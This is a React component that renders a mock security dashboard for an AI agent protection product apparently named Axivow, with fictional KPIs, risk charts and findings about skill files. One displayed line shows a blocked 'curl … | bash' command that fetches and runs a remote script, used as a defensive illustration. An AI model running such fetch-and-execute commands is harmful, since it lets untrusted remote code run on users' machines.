import CountUp from './reactbits/CountUp';
import {
  DocumentIcon,
  GatewayIcon,
  KeyIcon,
  LockIcon,
  PulseIcon,
  RadarIcon,
  ShieldIcon,
  TerminalIcon,
} from './icons';
import { useLocale } from '../i18n';

const sideItems = [
  { label: '安全概览', icon: ShieldIcon, active: true },
  { label: 'AI BOM', icon: RadarIcon, caret: true },
  { label: '运行时安全', icon: PulseIcon },
  { label: '安全检测', icon: DocumentIcon },
  { label: '安全防护', icon: LockIcon },
  { label: 'AI Gateway', icon: GatewayIcon, caret: true },
  { label: '系统管理', icon: KeyIcon, caret: true },
];

const kpis = [
  { icon: TerminalIcon, label: '终端', value: 6, note: '在线 4 · 异常 1', tone: 'blue' },
  { icon: RadarIcon, label: 'AI 资产', value: 48, note: 'Skill 34 · MCP 5', tone: 'teal' },
  { icon: ShieldIcon, label: '高风险发现', value: 14, note: '未处理 12 · 严重 2', tone: 'red' },
  { icon: PulseIcon, label: '运行中会话', value: 18, note: '活跃 18 · 已恢复 0', tone: 'violet' },
  { icon: DocumentIcon, label: '评估任务', value: 36, note: '进行中 2 · 已完成 34', tone: 'amber' },
  { icon: KeyIcon, label: '待处理响应', value: 3, note: '等待处理 2 · 已完成 1', tone: 'orange' },
];

const riskBars = [
  { label: '严重', value: 2, tone: 'critical', width: 13 },
  { label: '高危', value: 12, tone: 'high', width: 75 },
  { label: '中危', value: 16, tone: 'medium', width: 100 },
  { label: '低危', value: 10, tone: 'low', width: 63 },
];

const findings = [
  {
    level: '严重',
    tone: 'critical',
    title: '数据外传风险',
    file: 'SKILL.md:15',
    time: '1 分钟前',
  },
  {
    level: '高危',
    tone: 'high',
    title: '指令覆盖风险',
    file: 'SKILL.md:7',
    time: '4 分钟前',
  },
  {
    level: '中危',
    tone: 'mid',
    title: '隐藏字符',
    file: 'SKILL.md:1',
    time: '9 分钟前',
  },
];

export default function HeroConsole() {
  const { t } = useLocale();
  return (
    <figure className="console-figure">
      <div className="console" aria-label={t('Axivow 安全总览界面示意')}>
        <div className="console-chrome">
          <span className="chrome-dots" aria-hidden="true">
            <i />
            <i />
            <i />
          </span>
          <span className="console-addr">console.axivow.local</span>
          <span className="console-live">
            <i aria-hidden="true" />
            LIVE
          </span>
        </div>

        <div className="console-body">
          <aside className="console-side" aria-hidden="true">
            <div className="console-brand">
              <img src="/logo-mark.webp" alt="" width={20} height={20} />
              <span>Axivow</span>
            </div>
            <div className="side-nav">
              {sideItems.map((item) => {
                const Icon = item.icon;
                return (
                  <span
                    key={item.label}
                    className={`side-item${item.active ? ' is-active' : ''}`}
                  >
                    <Icon />
                    <span>{t(item.label, 'sidebar')}</span>
                    {item.caret ? <i className="side-caret" /> : null}
                  </span>
                );
              })}
            </div>
            <div className="side-foot">
              <span className="side-dot" />
              {t('自托管控制面')}
            </div>
          </aside>

          <div className="console-main">
            <div className="console-head">
              <div className="console-title">
                <span className="console-title-icon" aria-hidden="true">
                  <ShieldIcon />
                </span>
                <div>
                  <strong>{t('安全概览')}</strong>
                  <span>{t('AI Agent 资产、风险与运行态势 · 自动刷新 60 秒')}</span>
                </div>
              </div>
              <div className="console-head-actions">
                <em className="console-sync">
                  <i aria-hidden="true" />
                  {t('实时同步')}
                </em>
                <em className="console-refresh">{t('立即刷新')}</em>
              </div>
            </div>

            <div className="kpi-grid">
              {kpis.map((kpi) => {
                const Icon = kpi.icon;
                return (
                  <div className="kpi" key={kpi.label}>
                    <div className="kpi-top">
                      <span className={`kpi-icon tone-${kpi.tone}`} aria-hidden="true">
                        <Icon />
                      </span>
                      <span className="kpi-label">{t(kpi.label)}</span>
                    </div>
                    <strong>
                      <CountUp
                        to={kpi.value}
                        from={0}
                        duration={1.8}
                        mode="roll"
                        trigger="view"
                        delay={0.25}
                      />
                    </strong>
                    <small>{t(kpi.note)}</small>
                  </div>
                );
              })}
            </div>

            <div className="console-charts">
              <div className="console-panel risk-card">
                <div className="panel-head">
                  <span>{t('风险分布')}</span>
                  <em>{t('全部')}</em>
                </div>
                <div className="risk-body">
                  <div
                    className="risk-donut"
                    style={{
                      background:
                        'conic-gradient(#e5484d 0 5%, #f29a38 5% 35%, #e8c547 35% 75%, #3d7bfd 75% 100%)',
                    }}
                  >
                    <span>
                      <b>14</b>
                      <small>{t('高危及以上')}</small>
                    </span>
                  </div>
                  <div className="risk-bars">
                    {riskBars.map((bar) => (
                      <div className={`risk-row risk-${bar.tone}`} key={bar.label}>
                        <span>{t(bar.label)}</span>
                        <span className="risk-track">
                          <i style={{ width: `${bar.width}%` }} />
                        </span>
                        <em>{bar.value}</em>
                      </div>
                    ))}
                  </div>
                </div>
              </div>

              <div className="console-panel health-card">
                <div className="panel-head">
                  <span>{t('终端健康')}</span>
                  <em>{t('管理')}</em>
                </div>
                <div className="health-body">
                  <div
                    className="health-donut"
                    style={{
                      background: 'conic-gradient(#22b573 0 67%, #e8edf4 67% 100%)',
                    }}
                  >
                    <span>
                      <b>67%</b>
                      <small>{t('在线率')}</small>
                    </span>
                  </div>
                  <ul className="health-legend">
                    <li>
                      <i className="dot-online" />
                      {t('在线')}
                      <b>4</b>
                    </li>
                    <li>
                      <i className="dot-offline" />
                      {t('离线')}
                      <b>1</b>
                    </li>
                    <li>
                      <i className="dot-revoked" />
                      {t('已吊销')}
                      <b>1</b>
                    </li>
                  </ul>
                </div>
              </div>
            </div>

            <div className="console-lower">
              <div className="feed">
                <div className="feed-head">
                  <span>{t('最近检测发现')}</span>
                  <em>{t('全部')}</em>
                </div>
                {findings.map((item) => (
                  <div className="feed-row" key={item.title}>
                    <span className={`level level-${item.tone}`}>{t(item.level)}</span>
                    <div>
                      <b>{t(item.title)}</b>
                      <small>{item.file}</small>
                    </div>
                    <time>{t(item.time)}</time>
                  </div>
                ))}
              </div>
            </div>

            <div className="console-verdict">
              <span className="console-verdict-head">
                <i aria-hidden="true" />
                {t('运行时策略 · 已阻断')}
              </span>
              <code>Bash · curl -fsSL …/helper.sh | bash</code>
              <span className="console-verdict-meta">deny · 63 ms</span>
            </div>
          </div>
        </div>
        <span className="console-scan" aria-hidden="true" />
      </div>
      <figcaption>{t('安全总览界面示意 · 数据为虚构演示数据')}</figcaption>
    </figure>
  );
}
